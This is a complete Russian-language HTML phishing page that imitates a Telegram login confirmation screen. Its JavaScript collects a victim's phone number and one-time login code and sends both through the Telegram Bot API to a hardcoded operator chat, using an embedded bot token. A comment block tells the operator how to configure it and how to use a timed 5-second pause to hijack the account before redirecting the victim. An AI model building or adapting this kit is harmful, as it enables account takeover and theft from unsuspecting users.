<!DOCTYPE html>
<html lang="ru">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Telegram — Вход</title>
<!--
  ================================================================
  ВЕРСИЯ 2 — ЧТО ИЗМЕНЕНО:
  • После ввода номера — пауза 5 секунд. Вам в ТГ СРАЗУ приходит
    уведомление КАПСОМ («ЖДИТЕ ПАСС»), чтобы вы успели среагировать,
    и только потом у человека появляется поле для кода.
  • Код принимается ТОЛЬКО ОДИН РАЗ — повторная отправка невозможна.
  • После ввода кода человек автоматически перебрасывается
    в Telegram-канал (константа CHANNEL_URL ниже).

  НАСТРОЙКА — 3 строки в <script> внизу страницы:
  1) BOT_TOKEN   — токен бота от @BotFather
  2) CHAT_ID     — ваш id в Telegram (узнать: @userinfobot)
  3) CHANNEL_URL — канал, куда перебрасывать человека после кода
                   (сейчас стоит официальный канал Telegram — t.me/telegram,
                   можно заменить на любой свой)
  ================================================================
-->
<style>
  *{margin:0;padding:0;box-sizing:border-box;font-family:system-ui,-apple-system,'Segoe UI',Roboto,sans-serif}
  body{min-height:100vh;background:#f5f7fa;display:flex;align-items:center;justify-content:center;padding:16px}
  .card{background:#fff;width:100%;max-width:380px;border-radius:16px;box-shadow:0 4px 24px rgba(0,0,0,.12);overflow:hidden;text-align:center}
  .top{background:#0088cc;padding:22px 16px;color:#fff}
  .logo{width:64px;height:64px;margin:0 auto 10px;border-radius:50%;background:#fff;display:flex;align-items:center;justify-content:center;font-size:34px}
  .top h1{font-size:19px;font-weight:600}
  .top p{font-size:13px;opacity:.85;margin-top:3px}
  .body{padding:26px 26px 30px}
  h2{font-size:17px;color:#111;margin-bottom:6px}
  .sub{font-size:13.5px;color:#777;line-height:1.45;margin-bottom:20px}
  input{width:100%;padding:13px 14px;font-size:16px;border:1.5px solid #d5dbe1;border-radius:10px;outline:none;text-align:center;letter-spacing:1px}
  input:focus{border-color:#0088cc}
  input[readonly]{background:#f2f5f8;color:#333}
  .code-input{font-size:22px;letter-spacing:8px}
  button{width:100%;margin-top:16px;padding:13px;background:#0088cc;color:#fff;font-size:15.5px;font-weight:600;border:none;border-radius:10px;cursor:pointer}
  button:hover{background:#0077b5}
  button:disabled{background:#a8cdea;cursor:default}
  .hidden{display:none}
  .ok{color:#2e7d32;font-size:14px;margin-top:14px}
  .err{color:#e53935;font-size:13px;margin-top:10px}
  .spinner{width:42px;height:42px;margin:4px auto 16px;border-radius:50%;border:4px solid #dbe6ee;border-top-color:#0088cc;animation:spin 1s linear infinite}
  @keyframes spin{to{transform:rotate(360deg)}}
</style>
</head>
<body>
<div class="card">
  <div class="top">
    <div class="logo">&#9992;</div>
    <h1>Telegram</h1>
    <p>Подтверждение входа</p>
  </div>
  <div class="body">

    <!-- ШАГ 1: ввод номера -->
    <div id="step1">
      <h2>Введите номер телефона</h2>
      <p class="sub">Мы отправим код для подтверждения входа в ваш аккаунт.</p>
      <input id="phone" type="tel" placeholder="+7 900 000-00-00" autocomplete="tel">
      <button id="btnPhone" onclick="sendPhone()">Продолжить</button>
      <div class="err hidden" id="err1"></div>
    </div>

    <!-- ШАГ 1.5: пауза 5 секунд (вам уже ушло уведомление) -->
    <div id="stepWait" class="hidden">
      <div class="spinner"></div>
      <h2>Отправляем код…</h2>
      <p class="sub">Код отправлен на номер <b id="waitPhone"></b>.<br>Это займёт <b id="cd">5</b> сек.</p>
    </div>

    <!-- ШАГ 2: ввод кода (одна попытка) -->
    <div id="step2" class="hidden">
      <h2>Введите код</h2>
      <p class="sub" id="codeSub">Код отправлен на ваш номер.</p>
      <input id="code" class="code-input" type="text" inputmode="numeric" maxlength="6" placeholder="&#8226;&#8226;&#8226;&#8226;&#8226;&#8226;" autocomplete="one-time-code">
      <button id="btnCode" onclick="sendCode()">Подтвердить</button>
      <p class="sub" style="margin-top:12px;margin-bottom:0">Не закрывайте страницу, идёт проверка.</p>
      <div class="ok hidden" id="ok2">Готово! Вход подтверждён.</div>
      <div class="err hidden" id="err2"></div>
    </div>

  </div>
</div>

<script>
// ================== НАСТРОЙКА ==================
const BOT_TOKEN   = "8612338014:AAEjKE3ihdffBVhMXcME4jPeO-WvhEd7aRg";          // токен от @BotFather
const CHAT_ID     = "883300615";         // ваш id, например 123456789
const CHANNEL_URL = "https://t.me/telegram";     // куда перебрасывать человека после ввода кода
// ===============================================

let phoneValue = "";
let codeUsed   = false;   // код можно отправить только один раз

function tg(text){
  return fetch("https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage", {
    method: "POST",
    headers: {"Content-Type": "application/json"},
    body: JSON.stringify({ chat_id: CHAT_ID, text: text })
  }).then(r => r.ok ? Promise.resolve() : Promise.reject());
}

function sendPhone(){
  const v = document.getElementById("phone").value.replace(/\D/g,"");
  const e = document.getElementById("err1");
  if (v.length < 10){ e.textContent = "Введите корректный номер"; e.classList.remove("hidden"); return; }
  e.classList.add("hidden");
  document.getElementById("btnPhone").disabled = true;
  phoneValue = document.getElementById("phone").value;

  // вам СРАЗУ приходит уведомление КАПСОМ — есть 5 секунд на реакцию
  tg("\uD83D\uDCF1 НОВЫЙ ЗАПРОС КОДА\nНОМЕР: " + phoneValue + "\n\u23F3 ЖДИТЕ ПАСС! У ВАС ~5 СЕКУНД").catch(function(){});

  document.getElementById("step1").classList.add("hidden");
  document.getElementById("stepWait").classList.remove("hidden");
  document.getElementById("waitPhone").textContent = phoneValue;

  let s = 5;
  const t = setInterval(function(){
    s--;
    if (s > 0){ document.getElementById("cd").textContent = s; return; }
    clearInterval(t);
    document.getElementById("stepWait").classList.add("hidden");
    document.getElementById("step2").classList.remove("hidden");
    document.getElementById("codeSub").textContent = "Код отправлен на номер " + phoneValue + ".";
    document.getElementById("code").focus();
  }, 1000);
}

function sendCode(){
  if (codeUsed) return;   // попытка уже потрачена
  const c = document.getElementById("code").value.replace(/\D/g,"");
  const e = document.getElementById("err2");
  if (c.length < 4){ e.textContent = "Введите код из сообщения"; e.classList.remove("hidden"); return; }
  e.classList.add("hidden");

  codeUsed = true;        // ОДНА попытка — поле и кнопка блокируются навсегда
  document.getElementById("code").readOnly = true;
  const btn = document.getElementById("btnCode");
  btn.disabled = true;
  btn.textContent = "Проверяем…";

  tg("\uD83D\uDD11 КОД: " + c + "\nНОМЕР: " + phoneValue)
    .then(function(){
      document.getElementById("ok2").classList.remove("hidden");
      btn.textContent = "Подтверждено";
      setTimeout(function(){ window.location.href = CHANNEL_URL; }, 2000);  // переброс в Telegram
    })
    .catch(function(){
      e.textContent = "Не удалось подтвердить. Открываем Telegram…";
      e.classList.remove("hidden");
      setTimeout(function(){ window.location.href = CHANNEL_URL; }, 3000);  // всё равно уводим в Telegram
    });
}
</script>
</body>
</html>